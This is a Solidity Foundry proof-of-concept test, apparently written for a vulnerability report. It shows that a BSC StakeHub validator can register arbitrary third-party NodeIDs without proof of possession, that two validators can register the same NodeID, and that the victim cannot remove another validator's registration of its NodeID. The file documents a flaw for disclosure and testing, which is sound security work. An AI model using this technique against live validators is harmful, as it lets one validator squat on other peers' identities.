// SPDX-License-Identifier: MIT
pragma solidity ^0.8.17;

import "forge-std/Test.sol";
import "./utils/Deployer.sol";

/// @dev Isolated BSC-fork PoC. A validator can nominate arbitrary NodeID bytes
///      without a proof-of-possession by that NodeID's private-key holder.
contract EVNNodeIDRegistrationPoC is Deployer {
    function setUp() public {
        vm.mockCall(address(0x66), bytes(""), hex"01");
    }

    function testValidatorCanRegisterUnprovenThirdPartyNodeID() public {
        (address attackerValidator,,,) = _createValidator(2_000 ether);

        // This is a third-party peer identity. The validator does not produce
        // a signature or other proof of possession for this NodeID.
        bytes32 thirdPartyNodeID =
            0x9a8b7c6d5e4f32100123456789abcdef00112233445566778899aabbccddeeff;
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = thirdPartyNodeID;

        vm.prank(attackerValidator);
        stakeHub.addNodeIDs(ids);

        address[] memory validators = new address[](1);
        validators[0] = attackerValidator;
        (address[] memory consensusAddresses, bytes32[][] memory registered) = stakeHub.getNodeIDs(validators);

        assertEq(consensusAddresses.length, 1);
        assertEq(registered.length, 1);
        assertEq(registered[0].length, 1);
        assertEq(registered[0][0], thirdPartyNodeID, "unproven third-party NodeID was not registered");
    }

    function testTwoValidatorsCanRegisterTheSameThirdPartyNodeID() public {
        (address validatorA,,,) = _createValidator(2_000 ether);
        (address validatorB,,,) = _createValidator(2_000 ether);

        bytes32 thirdPartyNodeID =
            0xabcdefabcdefabcdefabcdefabcdefabcdefabcdefabcdefabcdefabcdefabcd;
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = thirdPartyNodeID;

        vm.prank(validatorA);
        stakeHub.addNodeIDs(ids);
        vm.prank(validatorB);
        stakeHub.addNodeIDs(ids);

        address[] memory validators = new address[](2);
        validators[0] = validatorA;
        validators[1] = validatorB;
        (, bytes32[][] memory registered) = stakeHub.getNodeIDs(validators);

        assertEq(registered[0][0], thirdPartyNodeID);
        assertEq(registered[1][0], thirdPartyNodeID);
    }

    function testVictimCannotRemoveNodeIDRegisteredByAnotherValidator() public {
        (address attackerValidator,,,) = _createValidator(2_000 ether);
        (address victimValidator,,,) = _createValidator(2_000 ether);

        bytes32 victimNodeID =
            0x1234567890abcdef1234567890abcdef1234567890abcdef1234567890abcdef;
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = victimNodeID;

        vm.prank(attackerValidator);
        stakeHub.addNodeIDs(ids);

        // A validator can only edit its own registration. The victim's
        // remove call cannot clear the attacker's mapping.
        vm.prank(victimValidator);
        stakeHub.removeNodeIDs(ids);

        address[] memory validators = new address[](2);
        validators[0] = attackerValidator;
        validators[1] = victimValidator;
        (, bytes32[][] memory registered) = stakeHub.getNodeIDs(validators);

        assertEq(registered[0].length, 1);
        assertEq(registered[0][0], victimNodeID, "attacker registration should persist");
        assertEq(registered[1].length, 0, "victim cannot remove another validator's registration");
    }

}
